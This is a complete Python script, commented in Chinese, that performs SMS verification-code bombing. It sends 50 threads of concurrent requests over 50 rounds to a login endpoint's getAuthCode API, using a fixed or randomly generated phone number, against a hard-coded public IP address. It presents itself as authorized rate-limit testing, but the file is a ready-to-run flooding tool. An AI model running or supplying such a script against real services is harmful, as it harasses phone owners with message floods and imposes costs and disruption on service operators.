#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
API6 自动化滥用示例 - 短信验证码轰炸（授权测试）

并发调用 /app/sso/getAuthCode?telephone=xxx 模拟短信轰炸，
用于评估验证码接口的限流、人机校验和风控能力。

仅用于授权安全测试，请勿用于任何未授权环境！
"""

import sys
import time
import random
import string
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed


def log(msg, level="INFO"):
    ts = time.strftime("%H:%M:%S", time.localtime())
    prefix = {
        "SUCCESS": "[+]",
        "ERROR": "[-]",
        "INFO": "[+]",
        "WARN": "[*]",
        "ATTACK": "[!]"
    }
    print(f"{prefix.get(level, '[+]')} {ts} {msg}")


def generate_phone(base_prefix: str = "138") -> str:
    return base_prefix + ''.join(random.choices(string.digits, k=8))


def request_auth_code(session: requests.Session, base_url: str, phone: str, timeout: int = 10) -> int:
    url = f"{base_url.rstrip('/')}/app/sso/getAuthCode"
    try:
        resp = session.get(url, params={"telephone": phone}, timeout=timeout)
        return resp.status_code
    except Exception:
        return -1


def run_sms_bomb(base_url: str, fixed_phone: str, threads: int, rounds: int, delay_ms: int) -> None:
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept': 'application/json'
    })

    log(f"开始短信验证码并发测试: 线程={threads}, 轮次={rounds}, 间隔={delay_ms}ms", "ATTACK")
    url = f"{base_url.rstrip('/')}/app/sso/getAuthCode"
    log(f"目标: {url}")

    success, fail = 0, 0
    for r in range(rounds):
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = []
            for _ in range(threads):
                phone = fixed_phone or generate_phone()
                futures.append(executor.submit(request_auth_code, session, base_url, phone))
            for fut in as_completed(futures):
                code = fut.result()
                if code == 200:
                    success += 1
                else:
                    fail += 1
        if delay_ms > 0:
            time.sleep(delay_ms / 1000.0)

    log(f"完成: 成功={success}, 失败={fail}", "ATTACK")


def main(argv):
    # 硬编码参数
    BASE_URL = "http://8.155.35.211/app"
    FIXED_PHONE = "13800000000"  # 为空则随机
    THREADS = 50
    ROUNDS = 50
    DELAY_MS = 10

    print("⚠️  仅用于授权安全测试！\n")
    run_sms_bomb(BASE_URL, FIXED_PHONE, THREADS, ROUNDS, DELAY_MS)


if __name__ == "__main__":
    main(sys.argv[1:])


